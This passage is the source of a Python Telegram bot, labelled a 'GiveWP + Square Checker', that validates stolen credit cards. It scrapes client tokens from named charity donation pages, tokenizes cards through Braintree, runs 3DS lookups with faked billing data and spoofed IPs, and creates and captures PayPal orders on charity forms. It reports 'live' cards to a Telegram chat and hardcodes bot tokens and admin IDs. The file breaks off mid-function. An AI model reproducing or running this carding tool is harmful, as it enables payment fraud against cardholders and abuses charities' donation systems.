#!/usr/bin/env python3
# ============================================================
#  main.py — GiveWP + Square Checker (integrated, final)
#  CHARGE = redirect to receipt only
#  Square INSUFFICIENT_FUNDS = LIVE
#  HIT on every CHARGE/LIVE — individual + file
#  Braintree 3DS: no HIT at all
# ============================================================

import telebot
from telebot.async_telebot import AsyncTeleBot
from telebot import types
import os
import re
import sys
import time
import random
import string
import asyncio
import httpx
import json
import base64
from urllib.parse import urlparse
from fake_useragent import UserAgent
from datetime import datetime
from faker import Faker

from telethon import TelegramClient, functions, types as tl_types
from telethon.sessions import StringSession
from telethon.errors import (
    InviteRequestSentError, ChannelPrivateError, FloodWaitError,
    UsernameNotOccupiedError, UsernameInvalidError, ChatAdminRequiredError,
    AuthKeyUnregisteredError, RPCError,
)
from telethon.tl.functions.channels import JoinChannelRequest
from telethon.tl.functions.messages import ImportChatInviteRequest, CheckChatInviteRequest

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

fake = Faker()

# ═══════════════════ Telethon API ═══════════════════
TG_API_ID = 38931013
TG_API_HASH = "706997d42dd0e79e3d12debc1816001b"
TG_SESSION_FILE = "session.txt"
# ════════════════════════════════════════════════════

# ==================== Braintree Config ====================
SITE_URL = "https://cllsupport.org.uk"
DONATE_URL = f"{SITE_URL}/donate/"
BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"

STATUS_MAP = {
    "authenticate_successful": "PASSED",
    "authenticate_attempt_successful": "PASSED",
    "challenge_required": "OTP_REQUIRED",
    "authenticate_frictionless_failed": "OTP_REQUIRED",
    "lookup_card_error": "NOT_ENROLLED",
    "authenticate_rejected": "DECLINED",
    "lookup_error": "ERROR",
    "authenticate_unavailable": "NOT_ENROLLED",
    "authenticate_error": "ERROR",
    "no_response": "FAILED",
}
STATUS_EMOJI = {"PASSED": "✅", "OTP_REQUIRED": "🔐", "NOT_ENROLLED": "⚠️",
                "DECLINED": "🚫", "FAILED": "❌", "ERROR": "❌"}

# ==================== Square Config ====================
SQUARE_DEFAULT_URL = "https://www.andrewscenter.com/donate/"

# ==================== Settings ====================
TOKEN = '8840828420:AAEzYToODDQIt-gSl89FmaDNhytOH9t4W6M'
ADMINS = [6843321125]
VIP_USERS = {}
ALL_USERS = set()
GATEWAYS = []
stop_users = {}
last_check_time = {}
ANTI_SPAM_SECONDS = 7
CODES = {}
gateway_index = 0
STRIPE_KEYS = {}
pending_files = {}
hit_counter = 0
HIT_CHAT_ID = -1002429830194
VIP_FILE_LIMIT = 2000
SPLIT_MIN_PER_PART = 300

SCR_LIMITS = {"free": 10000, "vip": 50000, "admin": 100000}

BIN_CACHE = {}
PAYPAL_SESSIONS = {}
PAYPAL_SESSION_TTL = 900

SQUARE_PW_LOCK = asyncio.Lock()
SQUARE_URL_FILE = "square_url.txt"

bot = AsyncTeleBot(TOKEN, parse_mode="HTML")

def kb(rows):
    return json.dumps({"inline_keyboard": rows})

# ==================== Telethon ====================
tg_client = None
tg_lock = asyncio.Lock()

def _load_session():
    if os.path.exists(TG_SESSION_FILE):
        try:
            with open(TG_SESSION_FILE, "r") as f:
                return f.read().strip()
        except Exception:
            return None
    return None

async def init_telethon():
    global tg_client
    if not TG_API_ID or not TG_API_HASH: return False
    s = _load_session()
    if not s: return False
    try:
        try: StringSession(s)
        except Exception: return False
        tg_client = TelegramClient(StringSession(s), TG_API_ID, TG_API_HASH)
        await tg_client.connect()
        if not await tg_client.is_user_authorized():
            await tg_client.disconnect()
            tg_client = None
            return False
        return True
    except Exception:
        tg_client = None
        return False

async def reload_telethon(new_session):
    global tg_client
    async with tg_lock:
        if tg_client:
            try: await tg_client.disconnect()
            except Exception: pass
            tg_client = None
        with open(TG_SESSION_FILE, "w") as f:
            f.write(new_session)
        return await init_telethon()

# ==================== Card Regex ====================
CARD_REGEX = re.compile(
    r'(?<!\d)(\d{12,19})\s*[|:/\s]\s*(\d{1,2})\s*[|:/\s]\s*(\d{2,4})\s*[|:/\s]\s*(\d{3,4})(?!\d)'
)

def normalize_card(card):
    parts = card.split("|")
    if len(parts) < 4: return None
    try:
        num, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        if len(num) < 12 or len(num) > 19 or not num.isdigit(): return None
        m = int(mm)
        if m < 1 or m > 12: return None
        if len(yy) == 2: yy = "20" + yy
        if len(yy) != 4: return None
        y = int(yy)
        if y < 2000 or y > 2099: return None
        if len(cvv) < 3 or len(cvv) > 4 or not cvv.isdigit(): return None
        return f"{num}|{m:02d}|{yy}|{cvv}"
    except Exception:
        return None

def is_expired(card):
    try:
        p = card.split("|")
        m = int(p[1]); y = int(p[2])
        now = datetime.now()
        return y < now.year or (y == now.year and m < now.month)
    except Exception:
        return True

def extract_cards_from_text(text):
    out = []
    for m in CARD_REGEX.finditer(text):
        n, mm, yy, cvv = m.groups()
        c = normalize_card(f"{n}|{mm}|{yy}|{cvv}")
        if c: out.append(c)
    return out

# ==================== BIN ====================
async def get_bin_info(bin_number):
    if bin_number in BIN_CACHE: return BIN_CACHE[bin_number]
    for url in [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200: continue
            data = r.json()
            brand = data.get("scheme") or data.get("brand") or data.get("type")
            card_type = data.get("type") or data.get("card_type")
            bank = data.get("bank", {}).get("name") if isinstance(data.get("bank"), dict) else data.get("bank")
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not bank: bank = data.get("issuer") or data.get("bank_name")
            if not country: country = data.get("country_name")
            if brand or bank or country:
                result = (f"{brand or 'Unknown'} - {card_type or 'Unknown'}", bank or "Unknown", country or "Unknown")
                BIN_CACHE[bin_number] = result
                return result
        except Exception:
            continue
        await asyncio.sleep(0.3)
    return "Unknown", "Unknown", "Unknown"

async def get_country_code(bin_number):
    if bin_number in BIN_CACHE:
        return BIN_CACHE[bin_number][2]
    for url in [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200: continue
            data = r.json()
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not country: country = data.get("country_name")
            if country: return country
        except Exception:
            continue
        await asyncio.sleep(0.3)
    return "Unknown"

# ==================== Premium Emoji ====================
PREMIUM_EMOJI_IDS = {
    "⚡": "6037229996622225123", "📌": "6037597564218384009", "🤖": "6039619012051082706",
    "🔥": "5206607081334906820", "💳": "5445353829304387411", "💵": "5197434882321567830",
    "❌": "6039615816595414817", "⏱": "5382194935057372936", "🏦": "5332455502917949981",
    "🌐": "5447410659077661506", "👤": "6041709716231429926", "🛡": "5197288647275071607",
    "👑": "5256143829672672750", "🔗": "5933844889652432294", "📊": "5231200819986047254",
    "🚀": "5195033767969839232", "💎": "5352836170709474118", "✅": "6034891730526935918",
    "👥": "6046639187636003094", "🦾": "6042051651462766312", "🌟": "5956369596528204273",
    "💰": "6125337376639161874", "🎉": "6039789659691688114", "🔈": "5388632425314140043",
    "😂": "5352615886131831104", "⭐": "6034999602925542852", "🎺": "5929509352095354418",
    "👁": "5976794472418121581", "💀": "5976323628038363401", "🛑": "5260293700088511294",
    "🧹": "5260293700088511294", "📁": "5260293700088511294", "🔧": "6026056450223116307",
    "📤": "6026056450223116307", "📥": "6026056450223116307", "😱": "5222466772061436244",
    "🎁": "6026316531967726726", "⏸": "6026056450223116307", "💸": "5231449120635370684",
    "🛍": "5229064374403998351", "🔜": "5440621591387980068", "⏹": "5359543311897998264",
    "ADMIN": "6125216237086579378", "GATE": "5929335569128623821", "BOT": "6039619012051082706",
    "VIP": "6039601162167000043", "TOOLS": "6026056450223116307",
    "PAYPAL": "5445353829304387411", "STRIPE": "5206607081334906820",
    "⛔": "6041670868252237690", "⏺": "6026056450223116307", "😬": "6125216237086579378",
    "💸️": "6122682287986317242",
}

def premium_emoji(text):
    if not text: return text
    result = text
    for emoji in sorted(PREMIUM_EMOJI_IDS.keys(), key=len, reverse=True):
        if emoji in result:
            result = result.replace(emoji, f'<tg-emoji emoji-id="{PREMIUM_EMOJI_IDS[emoji]}">{emoji}</tg-emoji>')
    return result

def get_user_status(user_id):
    if user_id in ADMINS: return "Admin 👑"
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return "Premium 💎"
    return "Free User 🤖"

def get_scr_limit(user_id):
    if user_id in ADMINS: return SCR_LIMITS["admin"]
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return SCR_LIMITS["vip"]
    return SCR_LIMITS["free"]

# ==================== Ban ====================
BLOCK_FILE = "blockusers.txt"
def load_blocked():
    if not os.path.exists(BLOCK_FILE):
        open(BLOCK_FILE, "w").close(); return set()
    with open(BLOCK_FILE, "r") as f:
        return set(l.strip() for l in f if l.strip())
def save_blocked(s):
    with open(BLOCK_FILE, "w") as f:
        for uid in s: f.write(f"{uid}\n")
def is_banned(uid): return str(uid) in load_blocked()
def add_ban(uid):
    s = load_blocked(); s.add(str(uid)); save_blocked(s)
def remove_ban(uid):
    s = load_blocked(); s.discard(str(uid)); save_blocked(s)
def banned_guard(message):
    if is_banned(message.from_user.id):
        try: asyncio.create_task(bot.reply_to(message, premium_emoji("⛔ You can no longer use the bot. Please contact the admin.")))
        except Exception: pass
        return True
    return False

# ==================== Braintree ====================
class BraintreeChecker:
    def __init__(self):
        self.session = httpx.Client(timeout=20)
        self.auth = None
        self.merch = None
        self.last_refresh = 0

    def refresh(self, force=False):
        now = time.time()
        if not force and self.auth and self.merch and (now - self.last_refresh) < 300:
            return True
        try:
            r = self.session.get(DONATE_URL)
            m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
            if not m:
                m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
            if m:
                decoded = base64.b64decode(m.group(1)).decode("utf-8")
                data = json.loads(decoded)
                self.auth = data.get("authorizationFingerprint", "")
                self.merch = data.get("merchantId", "")
                self.last_refresh = now
                return bool(self.auth and self.merch)
        except Exception:
            pass
        return False

    def tokenize_card(self, cc, mm, yy, cvv):
        if len(yy) == 2: yy = "20" + yy
        query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
        }"""
        variables = {"input": {"creditCard": {"number": cc, "expirationMonth": mm,
                       "expirationYear": yy, "cvv": cvv}, "options": {"validate": False}}}
        headers = {"User-Agent": fake.user_agent(), "Accept": "application/json",
                   "Authorization": f"Bearer {self.auth}", "Braintree-Version": "2018-05-10",
                   "Content-Type": "application/json"}
        body = {"clientSdkMetadata": {"source": "client", "integration": "custom",
                "sessionId": str(fake.uuid4())}, "query": query, "variables": variables,
                "operationName": "TokenizeCreditCard"}
        resp = self.session.post(BRAINTREE_GRAPHQL, headers=headers, json=body)
        data = resp.json()
        if "errors" in data:
            return None, None, None, data["errors"][0].get("message", "Unknown")
        token = data["data"]["tokenizeCreditCard"]["token"]
        ci = data["data"]["tokenizeCreditCard"]["creditCard"]
        return token, ci.get("last4", ""), ci.get("brandCode", "VISA"), None

    def lookup_3ds(self, token, cc):
        url = f"{BRAINTREE_API}/merchants/{self.merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"
        payload = {
            "amount": "1.00", "browserColorDepth": 24, "browserJavaEnabled": False,
            "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
            "browserScreenHeight": 800, "browserScreenWidth": 360,
            "browserTimeZone": -345, "deviceChannel": "Browser",
            "additionalInfo": {"ipAddress": fake.ipv4(), "billingLine1": "New York",
                "billingCity": "New York", "billingState": "NY", "billingPostalCode": "10080",
                "billingCountryCode": "US", "billingPhoneNumber": "998773772",
                "billingGivenName": "John", "billingSurname": "Doe",
                "email": f"john{random.randint(100, 999)}@gmail.com"},
            "bin": cc[:6], "dfReferenceId": f"0_{fake.uuid4()}",
            "clientMetadata": {"requestedThreeDSecureVersion": "2", "sdkVersion": "web/3.115.1",
                "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                "issuerDeviceDataCollectionResult": True},
            "authorizationFingerprint": self.auth,
            "braintreeLibraryVersion": "braintree/web/3.115.1",
            "_meta": {"merchantAppId": "cllsupport.org.uk", "platform": "web",
                "sdkVersion": "3.115.1", "source": "client", "integration": "custom",
                "integrationType": "custom", "sessionId": str(fake.uuid4())},
        }
        resp = self.session.post(url, headers={"User-Agent": fake.user_agent(),
            "Accept": "application/json", "Content-Type": "application/json"}, json=payload)
        if resp.status_code in [200, 201] and resp.text.strip():
            return resp.json()
        return {}

    def parse_status(self, lookup):
        try: return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
        except Exception:
            ls = json.dumps(lookup)
            for code in STATUS_MAP:
                if code in ls: return code
        return "no_response"

    def get_enrolled(self, lookup, result_code):
        try:
            e = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
            return {"Y": "ENROLLED", "N": "NOT_ENROLLED", "U": "UNKNOWN"}.get(e, "UNKNOWN")
        except Exception:
            pass
        emap = {"authenticate_successful": "ENROLLED", "authenticate_attempt_successful": "ENROLLED",
                "challenge_required": "ENROLLED", "authenticate_frictionless_failed": "ENROLLED",
                "lookup_card_error": "NOT_ENROLLED", "authenticate_rejected": "ENROLLED",
                "lookup_error": "NOT_ENROLLED", "authenticate_unavailable": "NOT_ENROLLED",
                "authenticate_error": "NOT_ENROLLED", "no_response": "UNKNOWN"}
        return emap.get(result_code, "UNKNOWN")

    def check_card(self, card_input):
        parts = card_input.strip().replace('/', '|').split('|')
        if len(parts) < 4:
            return {'status': 'ERROR', 'message': 'INVALID_FORMAT', 'brand': 'UNKNOWN',
                    'last4': '0000', 'enrolled': 'N/A', 'time': 0}
        cc, mm, yy, cvv = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
        t0 = time.time()
        if not self.auth or not self.merch: self.refresh(force=True)
        token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)
        if not token and self.refresh(force=True):
            token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)
        if not token:
            return {'status': 'FAILED', 'message': err or 'TOKEN_FAILED',
                    'brand': self.detect_brand(cc), 'last4': cc[-4:], 'enrolled': 'N/A',
                    'time': time.time() - t0}
        lookup = self.lookup_3ds(token, cc)
        rc = self.parse_status(lookup)
        return {'status': STATUS_MAP.get(rc, "UNKNOWN"), 'message': rc,
                'brand': brand, 'last4': last4, 'enrolled': self.get_enrolled(lookup, rc),
                'time': time.time() - t0}

    @staticmethod
    def detect_brand(cc):
        if cc.startswith("4"): return "VISA"
        if cc.startswith("5"): return "MASTERCARD"
        if cc.startswith("3"): return "AMEX"
        if cc.startswith("6"): return "DISCOVER"
        return "UNKNOWN"

bt_checker = BraintreeChecker()

# ==================== PayPal ====================
api_semaphore = asyncio.Semaphore(6)
PAYPAL_RESPONSES = [
    'Payer cannot pay', 'INSUFFICIENT_FUNDS', 'ORDER_NOT_APPROVED', 'TRANSACTION_REFUSED',
    'PAYER_ACTION_REQUIRED', 'INSTRUMENT_DECLINED', 'CARD_DECLINED', 'PAYMENT_DENIED',
    'PAYER_CANNOT_PAY', 'EXPIRED_CARD', 'INVALID_PAYMENT_METHOD', 'DO_NOT_HONOR',
    'ACCOUNT_CLOSED', 'LOST_OR_STOLEN', 'CVV2_FAILURE', 'SUSPECTED_FRAUD',
    'INVALID_ACCOUNT', 'REATTEMPT_NOT_PERMITTED', 'ACCOUNT_BLOCKED_BY_ISSUER',
    'GENERIC_DECLINE', 'COMPLIANCE_VIOLATION', 'TRANSACTION_NOT_PERMITTED',
    'INVALID_TRANSACTION', 'RESTRICTED_OR_INACTIVE_ACCOUNT', 'SECURITY_VIOLATION',
    'INVALID_OR_RESTRICTED_CARD', 'EXPIRED_CREDIT_CARD', 'CRYPTOGRAPHIC_FAILURE',
    'TRANSACTION_CANNOT_BE_COMPLETED', 'DECLINED_PLEASE_RETRY', 'TX_ATTEMPTS_EXCEED_LIMIT',
    'PAYER_ACCOUNT_LOCKED_OR_CLOSED', 'DECLINED', 'UNPROCESSABLE_ENTITY',
    'VALIDATION_ERROR', 'INVALID_REQUEST', 'AUTHENTICATION_FAILURE', 'NOT_AUTHORIZED',
    'INVALID_CURRENCY', 'AMOUNT_MISMATCH', 'INVALID_PAYER_ID', 'INVALID_PAYEE_ID',
    'INVALID_PARAMETER', 'MISSING_REQUIRED_PARAMETER', 'DUPLICATE_REQUEST_ID',
    'INTERNAL_SERVER_ERROR', 'SERVICE_UNAVAILABLE', 'RATE_LIMIT_REACHED',
    'UNKNOWN_ERROR', 'CARD_TYPE_NOT_SUPPORTED',
]

class PayPalCommerce:
    def __init__(self, target_url=None):
        self.first_name = ["James", "John", "Robert", "Michael", "William", "David"]
        self.last_name = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia"]
        self.currency = "USD"
        self.minimum_amount = "1.00"
        self.r = httpx.Client(timeout=20, verify=False)
        self.uu = UserAgent()
        self.client_id = None
        self.access_token = None
        self.client_token = None
        self.form_data = {}
        self.ajax_url = None
        self.cookies = {}
        self._cached_html = ""
        self.target_url = target_url if target_url else 'https://www.sandiegoyokohamasistercity.org/donations/donation-form/'
        parsed = urlparse(self.target_url)
        self.url = parsed.netloc
        self.inurl = parsed.path + (f"?{parsed.query}" if parsed.query else "")
        self.email = f"{random.choice(self.first_name)}{random.randint(100, 999)}@gmail.com"
        self.is_valid_gateway = True
        self.gateway_type = 'paypal-commerce'
        self._init_and_extract()
        self._get_access_token()
        self._get_client_token()

    def _is_not_paypal_page(self, html):
        if not html: return True
        ind = ['paypal', 'client-id', 'client_id', 'admin-ajax', 'give-form', 'donation-form', 'give_paypal', 'paypal_commerce', 'givewp']
        return not any(i in html.lower() for i in ind)

    def _detect_gateway_type(self, html):
        hl = html.lower()
        if 'paypal-commerce' in hl or 'paypal_commerce' in hl: self.gateway_type = 'paypal-commerce'
        elif 'paypal_donations' in hl or 'paypal-donations' in hl: self.gateway_type = 'paypal_donations'
        elif 'paypal_standard' in hl or 'paypal-standard' in hl: self.gateway_type = 'paypal_standard'
        elif 'paypal_express' in hl or 'paypal-express' in hl: self.gateway_type = 'paypal_express'
        elif 'paypal' in hl: self.gateway_type = 'paypal'

    def _find_donation_form(self, html):
        for pattern in [r'<form[^>]*class=["\'][^"\']*give-form[^"\']*["\'][^>]*>(.*?)</form>',
                        r'<form[^>]*id=["\'][^"\']*give-form[^"\']*["\'][^>]*>(.*?)</form>']:
            m = re.search(pattern, html, re.DOTALL | re.IGNORECASE)
            if m:
                form_html = m.group(0); break
        else: return False
        fm = re.search(r'name=["\']give-form-id["\'][^>]*value=["\']([^"\']+)["\']', form_html)
        if fm: self.form_data['give-form-id'] = fm.group(1)
        hm = re.search(r'name=["\']give-form-hash["\'][^>]*value=["\']([^"\']+)["\']', form_html)
        if hm: self.form_data['give-form-hash'] = hm.group(1)
        gm = re.search(r'name=["\']give-gateway["\'][^>]*value=["\']([^"\']+)["\']', form_html)
        if gm:
            gv = gm.group(1).lower()
            if 'paypal' in gv: self.gateway_type = gv
            else: return False
        else:
            rm = re.search(r'<input[^>]*name=["\']give-gateway["\'][^>]*value=["\']([^"\']*paypal[^"\']*)["\']', form_html, re.IGNORECASE)
            if rm: self.gateway_type = rm.group(1).lower()
            else: return False
        if 'admin-ajax.php' in html: self.ajax_url = f'https://{self.url}/wp-admin/admin-ajax.php'
        return True

    def _extract_client_id(self, html):
        for p in [r'client-id="([^"]+)"', r'client_id["\']?\s*[:=]\s*["\']([^"\']+)',
                  r'data-client-id="([^"]+)"', r'clientId["\']?\s*[:=]\s*["\']([A-Za-z0-9_-]{20,})']:
            m = re.search(p, html, re.IGNORECASE)
            if m: self.client_id = m.group(1); return

    def _extract_form_data(self, html):
        for name, value in re.findall(r'<input[^>]*type="hidden"[^>]*name="([^"]+)"[^>]*value="([^"]*)"', html):
            self.form_data[name] = value
        for an, av in re.findall(r'data-([\w-]+)="([^"]+)"', html):
            if any(k in an.lower() for k in ['give', 'paypal', 'form', 'client', 'merchant', 'nonce', 'hash']):
                self.form_data[an] = av

    def _extract_ajax_url(self, html):
        if 'admin-ajax.php' in html: self.ajax_url = f'https://{self.url}/wp-admin/admin-ajax.php'
        elif 'wc-ajax' in html: self.ajax_url = f'https://{self.url}/?wc-ajax=checkout'

    def _extract_minimum_amount(self, html):
        for p in [r'minimum donation amount of \$([\d.]+)', r'data-min-amount=["\']([\d.]+)["\']',
                  r'data-minimum-amount=["\']([\d.]+)["\']', r'min-amount=["\']([\d.]+)["\']',
                  r'name="give-form-minimum"[^>]*value="([^"]+)"']:
            m = re.search(p, html, re.IGNORECASE)
            if m:
                try: float(m.group(1)); self.minimum_amount = m.group(1); return
                except Exception: continue

    def _extract_currency(self, html):
        for p in [r'name="give-currency"[^>]*value="([A-Z]{3})"', r'data-currency="([A-Z]{3})"',
                  r'"currency"\s*:\s*"([A-Z]{3})"']:
            m = re.search(p, html, re.IGNORECASE)
            if m: self.currency = m.group(1).upper(); return

    def _init_and_extract(self):
        try:
            headers = {'user-agent': self.uu.random,
                       'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                       'accept-language': 'en-US,en;q=0.9'}
            response = self.r.get(f'https://{self.url}{self.inurl}', headers=headers)
            self.cookies = dict(response.cookies)
            html = response.text
            self._cached_html = html
            if self._is_not_paypal_page(html): self.is_valid_gateway = False; return
            self._detect_gateway_type(html)
            if not self._find_donation_form(html): self.is_valid_gateway = False; return
            self._extract_client_id(html); self._extract_form_data(html)
            self._extract_ajax_url(html); self._extract_minimum_amount(html); self._extract_currency(html)
        except Exception:
            self.is_valid_gateway = False

    def _get_access_token(self):
        if not self.client_id: return None
        try:
            headers = {'user-agent': self.uu.random, 'accept': 'application/json',
                       'content-type': 'application/x-www-form-urlencoded'}
            response = self.r.post('https://api-m.paypal.com/v1/oauth2/token', headers=headers,
                                   data={'grant_type': 'client_credentials'}, auth=(self.client_id, ''))
            if response.status_code == 200:
                self.access_token = response.json().get('access_token')
                return self.access_token
        except Exception: pass
        return None

    def _get_client_token(self):
        if not self.ajax_url: return None
        try:
            for action in ['give_paypal_commerce_get_client_token', 'get_client_token', 'paypal_get_client_token']:
                data = {'action': action, 'form-id': self.form_data.get('give-form-id', '')}
                headers = {'user-agent': self.uu.random, 'x-requested-with': 'XMLHttpRequest',
                           'origin': f'https://{self.url}', 'referer': f'https://{self.url}{self.inurl}',
                           'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'}
                response = self.r.post(self.ajax_url, data=data, headers=headers, cookies=self.cookies)
                if response.status_code == 200 and response.text:
                    try:
                        jd = response.json()
                        if 'data' in jd:
                            if isinstance(jd['data'], dict):
                                self.client_token = jd['data'].get('client_token') or jd['data'].get('token')
                            elif isinstance(jd['data'], str):
                                self.client_token = jd['data']
                            if self.client_token: return self.client_token
                    except Exception: pass
        except Exception: pass
        return None

    def _build_form_data_from_html(self, html):
        m = re.search(r'<form[^>]*class=["\'][^"\']*give-form[^"\']*["\'][^>]*>(.*?)</form>', html, re.DOTALL | re.IGNORECASE)
        if not m: return {}
        form_html = m.group(1)
        levels = []
        for pid, amt in re.findall(r'data-price-id=["\']([^"\']+)["\'][^>]*data-price=["\']([^"\']+)["\']', form_html, re.IGNORECASE):
            try: float(amt); levels.append((pid, amt))
            except Exception: pass
        for amt, pid in re.findall(r'data-price=["\']([^"\']+)["\'][^>]*data-price-id=["\']([^"\']+)["\']', form_html, re.IGNORECASE):
            try: float(amt); levels.append((pid, amt))
            except Exception: pass
        for radio in re.findall(r'<input[^>]*type=["\']radio["\'][^>]*name=["\']give-amount["\'][^>]*>', form_html, re.IGNORECASE):
            pm = re.search(r'data-price-id=["\']([^"\']+)["\']', radio)
            vm = re.search(r'value=["\']([^"\']+)["\']', radio)
            if pm and vm:
                try: float(vm.group(1)); levels.append((pm.group(1), vm.group(1)))
                except Exception: pass
        for pid, amt in re.findall(r'<option[^>]*data-price-id=["\']([^"\']+)["\'][^>]*value=["\']([^"\']+)["\']', form_html, re.IGNORECASE):
            try: float(amt); levels.append((pid, amt))
            except Exception: pass
        sel_pid, sel_amount = ('custom', self.form_data.get('give-form-minimum') or self.minimum_amount)
        if levels:
            ls = sorted(levels, key=lambda x: float(x[1]))
            sel_pid, sel_amount = ls[0]
        sel_amount = re.sub(r'[^\d.]', '', str(sel_amount))
        data = {'give-form-id': self.form_data.get('give-form-id', ''),
                'give-form-hash': self.form_data.get('give-form-hash', ''),
                'give-gateway': self.gateway_type, 'give-amount': sel_amount,
                'give-currency': self.currency, 'payment-mode': self.gateway_type,
                'give-price-id': sel_pid}
        data['give_first'] = random.choice(self.first_name)
        data['give_last'] = random.choice(self.last_name)
        data['give_email'] = self.email
        data['give_title'] = random.choice(["Mr", "Mrs", "Ms", "Dr"])
        inputs = re.findall(r'<(?:input|select|textarea)[^>]*name=["\']([^"\']+)["\'][^>]*>', form_html, re.IGNORECASE)
        for k, v in {'give_company': '', 'give_comment': '', 'give_anonymous': '0',
                     'give-address1': '123 Main Street', 'give-city': 'New York City',
                     'give-state': 'NY', 'give-zip': '10001', 'give-country': 'US',
                     'give-phone': '2125551234', 'give_agree_to_terms': '1', 'give_tos_agree': '1'}.items():
            if k in inputs: data[k] = v
        return data

    def _create_order(self):
        if not self.is_valid_gateway: return None, "invalid_gateway"
        if self.ajax_url and self.form_data.get('give-form-hash'):
            oid, err = self._create_order_givewp()
            if oid: return oid, None
            if err: return None, err
        if self.access_token:
            oid, err = self._create_order_direct()
            if oid: return oid, None
            if err: return None, err
        return None, "all_order_methods_failed"

    def _create_order_givewp(self):
        if not self.ajax_url or not self.form_data.get('give-form-hash'): return None, "no_nonce_or_ajax"
        form_data = self._build_form_data_from_html(self._cached_html)
        headers = {'user-agent': self.uu.random, 'accept': 'application/json, text/javascript, */*; q=0.01',
                   'x-requested-with': 'XMLHttpRequest', 'origin': f'https://{self.url}',
                   'referer': f'https://{self.url}{self.inurl}',
                   'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'}
        try:
            response = self.r.post(self.ajax_url, params={'action': 'give_paypal_commerce_create_order'},
                                   headers=headers, data=form_data, cookies=self.cookies)
            if response.status_code == 200 and response.text:
                try:
                    jd = response.json()
                    if jd.get('success'):
                        dobj = jd.get('data', {})
                        if isinstance(dobj, dict) and 'id' in dobj: return dobj['id'], None
                        if isinstance(dobj, str): return dobj, None
                    em = None
                    if isinstance(jd.get('data'), dict):
                        em = jd['data'].get('error')
                        if isinstance(em, dict): em = em.get('message') or em.get('error')
                    if em: return None, f"create_order: {em}"
                except Exception:
                    return None, f"invalid_json: {response.text[:200]}"
        except Exception as e:
            return None, str(e)[:80]
        return None, "create_order: unknown"

    def _create_order_direct(self):
        if not self.access_token: return None, "no_access_token"
        try:
            headers = {'authorization': f'Bearer {self.access_token}', 'content-type': 'application/json',
                       'user-agent': self.uu.random, 'accept': 'application/json'}
            data = {'intent': 'CAPTURE',
                    'purchase_units': [{'amount': {'currency_code': self.currency, 'value': self.minimum_amount}}],
                    'application_context': {'shipping_preference': 'NO_SHIPPING', 'user_action': 'PAY_NOW'}}
            response = self.r.post('https://api-m.paypal.com/v2/checkout/orders', headers=headers, json=data)
            if response.status_code in [200, 201]:
                return response.json().get('id'), None
            return None, f"http_{response.status_code}"
        except Exception as e:
            return None, str(e)[:80]

    def _approve_order(self, order_id):
        if self.ajax_url and 'admin-ajax' in self.ajax_url:
            return self._approve_order_givewp(order_id)
        if self.access_token:
            try:
                headers = {'authorization': f'Bearer {self.access_token}',
                           'content-type': 'application/json', 'user-agent': self.uu.random}
                return self.r.post(f'https://api-m.paypal.com/v2/checkout/orders/{order_id}/capture', headers=headers)
            except Exception: pass
        return None

    def _approve_order_givewp(self, order_id):
        if not self.ajax_url: return None
        form_data = self._build_form_data_from_html(self._cached_html)
        headers = {'user-agent': self.uu.random, 'accept': 'application/json, text/javascript, */*; q=0.01',
                   'x-requested-with': 'XMLHttpRequest', 'origin': f'https://{self.url}',
                   'referer': f'https://{self.url}{self.inurl}',
                   'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'}
        try:
            return self.r.post(self.ajax_url, params={'action': 'give_paypal_commerce_approve_order', 'order': order_id},
                               headers=headers, data=form_data, cookies=self.cookies)
        except Exception: return None

    def _clean_response(self, text):
        if not text: return "DECLINED"
        ts = text.strip(); tl = ts.lower()
        if tl == 'true': return 'CHARGE 1.0'
        try:
            aj = json.loads(ts)
            if isinstance(aj, dict) and aj.get('success') is True:
                d = aj.get('data', {})
                if isinstance(d, dict):
                    order = d.get('order', {})
                    if isinstance(order, dict) and str(order.get('status', '')).upper() == 'COMPLETED':
                        return 'CHARGE 1.0'
        except Exception: pass
        if 'insufficient' in tl: return 'INSUFFICIENT_FUNDS'
        for pr in PAYPAL_RESPONSES:
            if pr in ts.upper():
                if pr == 'ORDER_NOT_APPROVED': return "Payer cannot pay for this transaction."
                return pr
        if len(ts) < 100: return "PAYER_ACTION_REQUIRED"
        return ts[:200]

    def Charge(self, ccx):
        try:
            if not self.is_valid_gateway: return "INVALID_GATEWAY"
            parts = ccx.strip().split("|")
            if len(parts) < 4: return "Invalid card format"
            n, mm, yy, cvc = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
            if "20" in yy: yy = yy.split("20")[1]
            expiry = f"20{yy}-{mm}"
            oid, err = self._create_order()
